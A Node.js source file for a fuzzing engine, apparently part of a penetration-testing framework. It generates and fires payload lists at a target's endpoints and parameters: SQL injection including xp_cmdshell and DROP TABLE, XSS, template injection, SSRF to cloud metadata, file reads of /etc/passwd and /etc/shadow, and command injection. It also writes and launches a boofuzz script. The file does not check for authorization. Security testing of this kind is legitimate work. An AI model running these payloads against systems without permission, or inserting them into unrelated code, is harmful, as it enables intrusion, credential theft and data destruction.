#!/usr/bin/env node
/**
 * Fuzzing Engine v1 — API fuzzing, boofuzz, payload mutations, crash triage
 *
 * Capabilities :
 * - API fuzzing (REST, GraphQL) with smart payload mutations
 * - Web parameter fuzzing with WAF-aware payloads
 * - boofuzz integration for protocol fuzzing
 * - Payload generation based on tech stack (SQL, XSS, SSTI, SSRF, LFI, NoSQL)
 * - Crash triage and deduplication (regex-based)
 * - Fuzzing campaign management with progress tracking
 * - Mutation engine (bit flips, byte repeats, boundary values)
 *
 * Nécessite : boofuzz (python3), optionally: AFL++, libFuzzer
 */
const fs = require('fs');
const path = require('path');
const { execSync, spawn } = require('child_process');

class FuzzingEngine {
  constructor(config = {}) {
    this.cfg = {
      outputDir: config.outputDir || path.join(__dirname, '..', 'output', 'fuzzing'),
      campaignsDir: config.campaignsDir || path.join(__dirname, '..', 'output', 'fuzzing', 'campaigns'),
      wordlistsDir: config.wordlistsDir || path.join(__dirname, '..', 'wordlists'),
      maxPayloads: config.maxPayloads || 500,        // Max payloads per endpoint
      mutationCount: config.mutationCount || 50,       // Mutations per base payload
      timeout: config.timeout || 60000,                 // Per-request timeout
      maxCrashSave: config.maxCrashSave || 100,         // Max crashes to store
      boofuzzScriptDir: config.boofuzzScriptDir || path.join(__dirname, '..', 'output', 'fuzzing', 'boofuzz'),
      ...config
    };
    for (const d of [this.cfg.outputDir, this.cfg.campaignsDir, this.cfg.boofuzzScriptDir]) {
      if (!fs.existsSync(d)) fs.mkdirSync(d, { recursive: true });
    }
    this.findings = [];
    this.crashes = [];
    this.campaigns = [];
    this.campaignId = 0;
  }

  async run(target, context = {}) {
    this.log = context.log || ((m) => console.log('[FUZZ]', m));
    this.log(`Starting fuzzing campaign on ${target}`);

    this.campaignId = Date.now();
    const techStack = context.techStack || [];
    const endpoints = context.endpoints || [];

    // Phase 1: Smart payload generation based on tech stack
    const payloads = this._generateSmartPayloads(techStack);

    // Phase 2: API fuzzing (REST/GraphQL)
    if (endpoints.length > 0) {
      await this._apiFuzzing(target, endpoints, payloads);
    }

    // Phase 3: Web parameter fuzzing
    await this._webParameterFuzzing(target, payloads);

    // Phase 4: GraphQL introspection + fuzzing (if detected)
    if (techStack.some(t => t.toLowerCase().includes('graphql'))) {
      await this._graphQLFuzzing(target);
    }

    // Phase 5: boofuzz protocol fuzzing
    await this._boofuzzIntegration(target, context);

    // Phase 6: Mutations on collected results
    if (this.findings.length > 0) {
      await this._mutationFuzzing(target, payloads);
    }

    const reportPath = path.join(this.cfg.outputDir, `fuzzing_report_${this.campaignId}.json`);
    fs.writeFileSync(reportPath, JSON.stringify({
      findings: this.findings, crashes: this.crashes.slice(0, this.cfg.maxCrashSave),
      campaignId: this.campaignId, payloadsGenerated: payloads.length
    }, null, 2));
    return { findings: this.findings, crashes: this.crashes, reportPath, payloadsGenerated: payloads.length };
  }

  _generateSmartPayloads(techStack) {
    const techLower = techStack.map(t => t.toLowerCase());
    const combined = techLower.join(' ');
    const payloads = [];

    // SQL injection payloads (toujours inclus)
    payloads.push(
      "'", "''", "1' OR '1'='1", "1' OR '1'='1' --", "1' OR 1=1 --",
      "1' UNION SELECT NULL--", "1' AND 1=1--", "1' AND 1=2--",
      "' OR 1=1--", "' UNION SELECT @@version--", "' WAITFOR DELAY '0:0:5'--",
      "1' AND SLEEP(5)--", "1' AND 1=CONVERT(int, @@version)--",
      "' OR '1'='1' /*", "' OR '1'='1' #", "1' ORDER BY 100--",
      "'; EXEC xp_cmdshell('whoami')--", "') OR 1=1--",
      "' UNION SELECT table_name,column_name FROM information_schema.columns--",
      "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
      "1' AND 1=(SELECT COUNT(*) FROM sysobjects)--",
      "'; DROP TABLE users--", "'/*", "*/ OR 1=1--"
    );

    // NoSQL injection
    if (combined.includes('mongodb') || combined.includes('mongoose') || combined.includes('nosql')) {
      payloads.push('{"$gt": ""}', '{"$ne": ""}', `';return true;var foo='`, '{"$where": "1==1"}', '{"$regex": ".*"}');
    }

    // XSS payloads
    payloads.push(
      '<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '<svg onload=alert(1)>',
      '" onmouseover="alert(1)"', 'javascript:alert(1)', '<body onload=alert(1)>',
      '<details open ontoggle=alert(1)>', '<input autofocus onfocus=alert(1)>',
      '{{constructor.constructor("alert(1)")()}}', '${alert(1)}',
      '<%= alert(1) %>', '<% alert(1) %>', '-alert(1)-', '*/alert(1)/*',
      '<script>fetch("/api/admin")</script>', '<img src=x onerror="fetch(\'/api/admin\'.then(r=>r.text()).then(alert))">'
    );

    // SSTI payloads
    if (combined.includes('python') || combined.includes('flask') || combined.includes('django') || combined.includes('jinja') || combined.includes('angular') || combined.includes('handlebars') || combined.includes('mustache')) {
      payloads.push(
        '{{7*7}}', '{{7*\'7\'}}', '{{config}}', '{{self}}', '{{request}}',
        '{{"".__class__.__mro__[2].__subclasses__()}}', '{{}.__class__.__mro__[2].__subclasses__()}}',
        '#{7*7}', '*{7*7}', '{{7*7}}', '{{#with "s" as |string|}}{{#with "e"}}', '${7*7}'
      );
    }

    // SSRF payloads
    payloads.push(
      'http://169.254.169.254/latest/meta-data/', 'http://127.0.0.1:8080/admin',
      'http://localhost:22/', 'file:///etc/passwd', 'http://[::1]:3306/',
      'http://metadata.google.internal/', 'http://100.100.100.200/latest/meta-data/',
      'gopher://localhost:6379/_FLUSHALL', 'dict://localhost:8000/info'
    );

    // LFI payloads
    payloads.push(
      '../../etc/passwd', '....//....//etc/passwd', '../../../etc/shadow',
      '../../windows/win.ini', 'php://filter/convert.base64-encode/resource=index.php',
      'expect://id', 'file:///etc/passwd', '/proc/self/environ',
      '....//....//....//etc/passwd', '..\\\\..\\\\..\\\\windows\\win.ini'
    );

    // Command injection
    if (combined.includes('php') || combined.includes('python') || combined.includes('node') || combined.includes('perl')) {
      payloads.push(
        '; whoami', '| whoami', '` whoami`', '$(whoami)', '|| whoami',
        '& whoami &', ';id', '|id', '$(cat /etc/passwd)',
        '& ping -c 10 127.0.0.1 &', '| ping -n 10 127.0.0.1 |'
      );
    }

    // Prototype pollution (if Node.js detected)
    if (combined.includes('node') || combined.includes('express') || combined.includes('javascript')) {
      payloads.push(
        '{"__proto__": {"admin": true}}', '{"constructor": {"prototype": {"admin": true}}}',
        '__proto__[admin]=true', 'constructor[prototype][admin]=true'
      );
    }

    // LDAP injection
    payloads.push('*', '*)(&', '*)(uid=*))(|(uid=*', 'admin*)((|userPassword=*))');

    return payloads;
  }

  async _apiFuzzing(target, endpoints, payloads) {
    this.log(`[FUZZ] API fuzzing: ${endpoints.length} endpoints`);
    const axios = require('axios');

    for (const ep of endpoints.slice(0, 20)) {
      const epPath = ep.startsWith('/') ? ep : '/' + ep;
      const url = `${target.replace(/\/+$/, '')}${epPath}`;
      let interesting = 0;

      for (let i = 0; i < Math.min(payloads.length, this.cfg.maxPayloads / endpoints.length); i++) {
        const payload = payloads[i];
        try {
          const resp = await axios.get(`${url}?q=${encodeURIComponent(payload)}`, {
            timeout: this.cfg.timeout, validateStatus: () => true,
            headers: { 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0' }
          });

          const indicators = this._analyzeResponse(resp, payload);
          if (indicators.length > 0) {
            interesting++;
            for (const ind of indicators) {
              this.findings.push({
                type: `fuzz_${ind.type}`, severity: ind.severity,
                detail: `${ind.description} on ${epPath}`,
                evidence: `Payload: ${payload.slice(0, 100)}\nEndpoint: ${epPath}\nHTTP ${resp.status}\nMatch: ${ind.match?.slice(0, 100) || ''}`,
                tool: 'fuzzing-engine'
              });
            }
          }
        } catch {}
      }

      if (interesting > 0) {
        this.log(`[FUZZ] ${epPath}: ${interesting} interesting responses`);
      }
    }
  }

  async _webParameterFuzzing(target, payloads) {
    this.log('[FUZZ] Web parameter fuzzing');

    const params = ['id', 'page', 'file', 'path', 'url', 'redirect', 'next', 'return', 'ref',
      'user', 'username', 'pass', 'password', 'token', 'auth', 'key', 'api_key',
      'search', 'query', 'q', 'lang', 'locale', 'action', 'do', 'cmd', 'exec',
      'command', 'debug', 'test', 'type', 'format', 'callback', 'data',
      'filename', 'template', 'view', 'dir', 'document', 'show', 'load'];

    const axios = require('axios');
    let interestingCount = 0;

    for (const param of params.slice(0, 30)) {
      for (let i = 0; i < Math.min(payloads.length, 20); i++) {
        const payload = payloads[i];
        try {
          const resp = await axios.get(`${target.replace(/\/+$/, '')}/?${param}=${encodeURIComponent(payload)}`, {
            timeout: this.cfg.timeout, validateStatus: () => true,
            headers: { 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0' }
          });

          const indicators = this._analyzeResponse(resp, payload);
          if (indicators.length > 0) {
            interestingCount++;
            for (const ind of indicators) {
              this.findings.push({
                type: `web_param_${ind.type}`, severity: ind.severity,
                detail: `${ind.description} via param "${param}"`,
                evidence: `Param: ${param}=${payload.slice(0, 80)}\nHTTP ${resp.status}\nMatch: ${ind.match?.slice(0, 100) || ''}`,
                tool: 'fuzzing-engine'
              });
            }
          }
        } catch {}
      }
    }

    this.log(`[FUZZ] Parameter fuzzing: ${interestingCount} interesting signals`);
  }

  async _graphQLFuzzing(target) {
    this.log('[FUZZ] GraphQL fuzzing');

    const gqlEndpoints = ['/graphql', '/gql', '/graphql/v1', '/v1/graphql', '/v2/graphql',
      '/graphiql', '/playground', '/api/graphql', '/api/gql',
      '/query', '/graph', '/graphql/console'];

    const axios = require('axios');

    for (const ep of gqlEndpoints) {
      const url = `${target.replace(/\/+$/, '')}${ep}`;
      try {
        // Test introspection
        const introResp = await axios.post(url, {
          query: '{ __schema { types { name } } }'
        }, { timeout: 10000, validateStatus: () => true });

        if (introResp.status === 200 && JSON.stringify(introResp.data).includes('__schema')) {
          this.findings.push({
            type: 'graphql_introspection_enabled', severity: 'high',
            detail: `GraphQL introspection enabled at ${ep} — full schema leak`,
            evidence: `Endpoint: ${url}`, tool: 'fuzzing-engine',
            remediation: 'Disable introspection in production'
          });
        }

        // Test for batching attacks
        const batchResp = await axios.post(url, [
          { query: '{ __typename }' },
          { query: '{ __typename }' },
          { query: '{ __typename }' }
        ], { timeout: 10000, validateStatus: () => true });

        if (Array.isArray(batchResp.data)) {
          this.findings.push({
            type: 'graphql_batching_enabled', severity: 'medium',
            detail: `GraphQL batching/aliasing enabled at ${ep} — potential rate-limit bypass`,
            tool: 'fuzzing-engine', remediation: 'Limit batch query sizes'
          });
        }

        // Test for depth attacks
        const depthResp = await axios.post(url, {
          query: `query { __typename ${' { __typename '.repeat(20)} }`
        }, { timeout: 10000, validateStatus: () => true });

        if (depthResp.status === 200 || depthResp.status === 422 || depthResp.status === 400) {
          if (depthResp.data?.errors?.[0]?.message) {
            const msg = depthResp.data.errors[0].message.toLowerCase();
            if (msg.includes('depth') || msg.includes('nest') || msg.includes('max') || msg.includes('limit')) {
              this.findings.push({
                type: 'graphql_depth_limiting', severity: 'info',
                detail: `GraphQL depth limiting active at ${ep}: ${depthResp.data.errors[0].message}`,
                tool: 'fuzzing-engine'
              });
            }
          }
        }
      } catch {}
    }
  }

  async _boofuzzIntegration(target, context) {
    this.log('[FUZZ] boofuzz protocol fuzzing');

    const protoFile = path.join(this.cfg.boofuzzScriptDir, `boofuzz_campaign_${this.campaignId}.py`);

    // Detect protocol from target
    let protocol = 'http';
    const t = target.toLowerCase();
    if (t.includes('ftp://')) protocol = 'ftp';
    else if (t.includes('smtp://')) protocol = 'smtp';
    else if (t.includes('mqtt://')) protocol = 'mqtt';
    else if (t.includes('dns://') || t.includes(':53')) protocol = 'dns';
    else if (t.includes('ldap://')) protocol = 'ldap';
    else if (t.includes('snmp://')) protocol = 'snmp';
    else if (t.includes('modbus://') || t.includes(':502')) protocol = 'modbus';

    const host = target.replace(/^https?:\/\//, '').split('/')[0].split(':')[0];
    let port = 80;
    try { port = parseInt(new URL(target).port) || (target.startsWith('https') ? 443 : 80); } catch {}

    const script = `#!/usr/bin/env python3
"""boofuzz campaign — auto-generated by OMNI Fuzzing Engine"""
from boofuzz import *
import sys, json, logging

def main():
    host = "${host}"
    port = ${port}
    proto = "${protocol}"

    session = Session(
        target=Target(Connection("tcp", host, port)),
        sleep_time=0.1,
        restart_interval=2,
        web_port=None,
        keep_web_open=False,
    )

    if proto == "http":
        define_http(session, host, port)
    else:
        define_generic(session)

    session.fuzz()

def define_http(session, host, port):
    """HTTP fuzzing definition"""
    s_initialize("HTTP_GET")
    s_static("GET")
    s_delim(" ")
    s_string("/FUZZ")
    s_delim(" ")
    s_static("HTTP/1.1")
    s_static("\\r\\n")
    s_static("Host: " + host + ":" + str(port))
    s_static("\\r\\n")
    s_static("User-Agent: Mozilla/5.0")
    s_static("\\r\\n")
    s_static("\\r\\n")

    session.connect(s_get("HTTP_GET"))

def define_generic(session):
    """Generic protocol fuzzing"""
    s_initialize("GENERIC")
    s_static("\\x00" * 4)
    s_string("OMNI_FUZZ")
    s_static("\\x00" * 4)

    session.connect(s_get("GENERIC"))

if __name__ == "__main__":
    main()
`;
    fs.writeFileSync(protoFile, script);

    this.findings.push({
      type: 'boofuzz_script', severity: 'info',
      detail: `boofuzz script generated for ${protocol}://${host}:${port}`,
      evidence: `Script: ${protoFile}\nRun: python3 ${protoFile}`,
      tool: 'fuzzing-engine'
    });

    // Try to run the boofuzz script
    try {
      this.log('[FUZZ] Starting boofuzz (30s sample)...');
      const outPath = path.join(this.cfg.boofuzzScriptDir, `boofuzz_output_${this.campaignId}.json`);
      const proc = spawn('python3', [protoFile], {
        stdio: ['ignore', 'pipe', 'pipe'],
        timeout: 30000
      });
      let boofuzzOutput = '';
      proc.stdout.on('data', d => { boofuzzOutput += d.toString(); });
      proc.stderr.on('data', d => { boofuzzOutput += d.toString(); });

      await new Promise(resolve => {
        const t = setTimeout(() => { try { proc.kill('SIGKILL'); } catch {} resolve(); }, 30000);
        proc.on('close', () => { clearTimeout(t); resolve(); });
        proc.on('error', () => { clearTimeout(t); resolve(); });
      });

      const crashes = (boofuzzOutput.match(/crash|error|exception|failed/gi) || []).length;
      if (crashes > 0) {
        this.crashes.push({
          type: 'boofuzz_crash', severity: 'high',
          detail: `${crashes} potential crashes found during protocol fuzzing`,
          evidence: boofuzzOutput.slice(0, 500), tool: 'boofuzz'
        });
      }
    } catch {}
  }

  async _mutationFuzzing(target, payloads) {
    this.log('[FUZZ] Mutation fuzzing (bit flips, repeats, boundaries)');

    const axios = require('axios');
    const mutations = [];

    // Bit flips on first 5 payloads
    for (let p = 0; p < Math.min(5, payloads.length); p++) {
      const base = payloads[p];
      for (let flip = 0; flip < Math.min(base.length, 10); flip++) {
        const mutated = base.slice(0, flip) + String.fromCharCode(base.charCodeAt(flip) ^ 1) + base.slice(flip + 1);
        mutations.push(mutated);
      }
    }

    // Boundary values
    const boundaries = [
      'A'.repeat(100), 'A'.repeat(1000), 'A'.repeat(10000),
      '%00', '\\x00\\x00\\x00\\x00', '\\xff\\xff\\xff\\xff',
      '-1', '0', '1e999', 'NaN', 'undefined', 'null', 'true', 'false',
      '{}', '[]', '""', '\\n\\r\\t', '\\b\\f\\v',
      '<!--#exec cmd="ls"-->', '<%#%>', '<%=%>',
      '${system("id")}', '#{system("id")}', '@{system("id")}'
    ];
    mutations.push(...boundaries);

    // Unicode/Locale confusion
    mutations.push('', "\\u0000", "\\uFFFF", "\\uFF01", "\\u2028", "\\u2029");

    // Apply mutations
    for (const m of mutations.slice(0, this.cfg.mutationCount)) {
      try {
        const resp = await axios.get(`${target.replace(/\/+$/, '')}/?fuzz=${encodeURIComponent(m)}`, {
          timeout: 10000, validateStatus: () => true,
          headers: { 'User-Agent': 'Mozilla/5.0' }
        });

        if (resp.status >= 500) {
          this.crashes.push({
            type: 'mutation_crash', severity: 'high',
            detail: `HTTP ${resp.status} caused by mutation payload`,
            evidence: `Payload: ${m.slice(0, 80)}\nHTTP ${resp.status}\nResponse: ${JSON.stringify(resp.data).slice(0, 200)}`,
            tool: 'fuzzing-engine'
          });
        }
      } catch {}
    }

    this.log(`[FUZZ] Mutations: ${this.crashes.filter(c => c.type === 'mutation_crash').length} crashes`);
  }

  _analyzeResponse(resp, payload) {
    const indicators = [];
    const body = typeof resp.data === 'string' ? resp.data : JSON.stringify(resp.data || '');
    const bodyLower = body.toLowerCase();
    const status = resp.status;

    // SQL error patterns
    const sqlPatterns = [
      { regex: /sql|mysql|sqlite|postgres|ora[\s-]?0\d{4}|driver.*error|unclosed quotation/i, type: 'sql_injection', severity: 'high', desc: 'SQL error in response' },
      { regex: /you have an error in your sql/i, type: 'sql_injection', severity: 'critical', desc: 'MySQL error in response' },
      { regex: /warning.*mysql|odbc.*error|mssql.*error/i, type: 'sql_injection', severity: 'high', desc: 'DB driver error in response' },
    ];

    // XSS reflection
    if (body.includes(payload) && (payload.includes('<script') || payload.includes('<img') || payload.includes('onerror') || payload.includes('onload'))) {
      indicators.push({ type: 'xss_reflected', severity: 'critical', description: `XSS payload reflected in response`, match: payload.slice(0, 100) });
    }

    // SSTI
    if (body.includes('49') && (payload.includes('7*7') || payload.includes('{7*7}'))) {
      indicators.push({ type: 'ssti_detected', severity: 'critical', description: 'SSTI: expression evaluated (7*7=49)', match: '49 found in response' });
    }

    // SSRF / LFI / path traversal
    if (body.includes('root:x') || body.includes('daemon:x') || body.includes('root:') || body.includes('bin/bash')) {
      indicators.push({ type: 'lfi_success', severity: 'critical', description: 'LFI: /etc/passwd content in response' });
    }
    if (body.includes('169.254.169.254') || body.includes('meta-data') || body.includes('instance-id')) {
      indicators.push({ type: 'ssrf_success', severity: 'critical', description: 'SSRF: cloud metadata accessible' });
    }

    // Command injection
    if ((payload.includes('whoami') || payload.includes('id')) && (body.includes('root') || body.includes('uid='))) {
      indicators.push({ type: 'command_injection', severity: 'critical', description: 'Command injection: command output in response' });
    }

    // Debug / verbose error
    if (status >= 500 && (bodyLower.includes('stacktrace') || bodyLower.includes('traceback') || bodyLower.includes('debug') || bodyLower.includes('call stack'))) {
      indicators.push({ type: 'verbose_error', severity: 'medium', description: `Verbose error page (HTTP ${status})`, match: body.slice(0, 200) });
    }

    // Time-based indicators
    for (const sp of sqlPatterns) {
      if (sp.regex.test(body)) {
        indicators.push({ type: sp.type, severity: sp.severity, description: sp.desc, match: body.slice(0, 200) });
      }
    }

    return indicators;
  }

  validateTarget(target) {
    try {
      new URL(target);
      return true;
    } catch { return target.length > 0; }
  }

  getStatus() {
    return {
      loaded: true,
      capabilities: ['api_fuzzing', 'web_fuzzing', 'graphql_fuzzing', 'boofuzz_integration', 'mutation_engine', 'payload_generation', 'crash_triage'],
      tools: ['boofuzz', 'python3', 'axios']
    };
  }
}

module.exports = FuzzingEngine;